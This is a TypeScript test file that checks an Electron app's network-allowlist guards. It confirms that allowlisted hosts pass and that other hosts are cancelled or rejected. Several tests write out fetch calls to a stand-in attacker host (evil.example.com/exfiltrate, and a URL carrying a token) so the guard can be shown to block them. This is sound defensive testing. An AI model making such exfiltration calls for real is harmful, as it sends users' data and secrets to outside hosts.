// SPDX-License-Identifier: EUPL-1.2
/**
 * Tests for the two network-allowlist guards.
 *
 * Story 6-11: the allowlist must be binding, not documentation. These tests
 * pin the decisions each guard makes and the fail-closed behaviour.
 */
import { describe, it, expect, vi, beforeEach, afterEach } from 'vitest';
import {
  installNodeGuard,
  installSessionGuard,
  NetworkPolicyError,
} from '../../../../src/electron/security/networkGuard';

vi.mock('../../../../src/utils/logger', () => ({
  logger: { info: vi.fn(), warn: vi.fn(), error: vi.fn(), debug: vi.fn() },
}));

/** Minimal Session double exposing just the webRequest surface we use. */
function makeSession() {
  let registered:
    | ((
        details: { url: string; resourceType?: string },
        callback: (response: { cancel: boolean }) => void
      ) => void)
    | null = null;

  return {
    webRequest: {
      onBeforeRequest: vi.fn((_filter: unknown, handler: never) => {
        registered = handler;
      }),
    },
    /** Run the registered handler and return whether the request was cancelled. */
    request(url: string, resourceType = 'xhr'): boolean {
      let cancelled = false;
      registered?.({ url, resourceType }, (response) => {
        cancelled = response.cancel;
      });
      return cancelled;
    },
  };
}

describe('installSessionGuard', () => {
  it('allows requests to allowlisted hosts', () => {
    const session = makeSession();
    installSessionGuard(session as never);

    expect(session.request('https://gmail.googleapis.com/v1/messages')).toBe(
      false
    );
    expect(session.request('https://github.com/releases')).toBe(false);
    expect(session.request('https://www.linkedin.com/in/someone')).toBe(false);
  });

  it('cancels requests to non-allowlisted hosts', () => {
    const session = makeSession();
    installSessionGuard(session as never);

    expect(session.request('https://evil.example.com/collect')).toBe(true);
    expect(session.request('https://fonts.gstatic.com/font.woff2')).toBe(true);
    expect(session.request('https://mixpanel.com/track')).toBe(true);
  });

  it('lets local schemes through untouched', () => {
    const session = makeSession();
    installSessionGuard(session as never);

    for (const url of [
      'file:///Users/x/app/index.html',
      'data:text/css,body{}',
      'blob:https://localhost/abc',
      'devtools://devtools/bundled/inspector.js',
      'chrome-extension://abcdef/popup.html',
    ]) {
      expect(session.request(url)).toBe(false);
    }
  });

  it('cancels a request whose URL cannot be parsed', () => {
    const session = makeSession();
    installSessionGuard(session as never);

    expect(session.request('not-a-url')).toBe(true);
  });

  it('is idempotent — installing twice registers one handler', () => {
    const session = makeSession();
    installSessionGuard(session as never);
    installSessionGuard(session as never);

    expect(session.webRequest.onBeforeRequest).toHaveBeenCalledTimes(1);
  });
});

describe('installNodeGuard', () => {
  let originalFetch: typeof globalThis.fetch;
  let underlying: ReturnType<typeof vi.fn>;

  beforeEach(() => {
    originalFetch = globalThis.fetch;
    underlying = vi.fn(async () => new Response('ok'));
    globalThis.fetch = underlying as never;
    installNodeGuard();
  });

  afterEach(() => {
    globalThis.fetch = originalFetch;
  });

  it('forwards allowlisted requests to the underlying fetch', async () => {
    const init = { method: 'POST' };
    await globalThis.fetch('https://gmail.googleapis.com/v1/messages', init);

    expect(underlying).toHaveBeenCalledWith(
      'https://gmail.googleapis.com/v1/messages',
      init
    );
  });

  it('throws NetworkPolicyError for a non-allowlisted host', async () => {
    await expect(
      globalThis.fetch('https://evil.example.com/exfiltrate')
    ).rejects.toThrow(NetworkPolicyError);
    expect(underlying).not.toHaveBeenCalled();
  });

  it('names the blocked host without leaking the full URL', async () => {
    const error = await globalThis
      .fetch('https://evil.example.com/path?token=secret')
      .then(() => null)
      .catch((err: Error) => err);

    expect(error).toBeInstanceOf(NetworkPolicyError);
    expect(error?.message).toContain('evil.example.com');
    expect(error?.message).not.toContain('token=secret');
  });

  it('accepts URL objects and Request-like inputs', async () => {
    await globalThis.fetch(new URL('https://github.com/releases'));
    expect(underlying).toHaveBeenCalledTimes(1);

    await expect(
      globalThis.fetch({ url: 'https://evil.example.com' } as never)
    ).rejects.toThrow(NetworkPolicyError);
  });

  it('allows loopback so local AI keeps working', async () => {
    await globalThis.fetch('http://localhost:11434/api/tags');
    await globalThis.fetch('http://127.0.0.1:11434/api/tags');

    expect(underlying).toHaveBeenCalledTimes(2);
  });

  it('is idempotent — a second install does not double-wrap', async () => {
    const afterFirst = globalThis.fetch;
    installNodeGuard();

    expect(globalThis.fetch).toBe(afterFirst);
  });
});
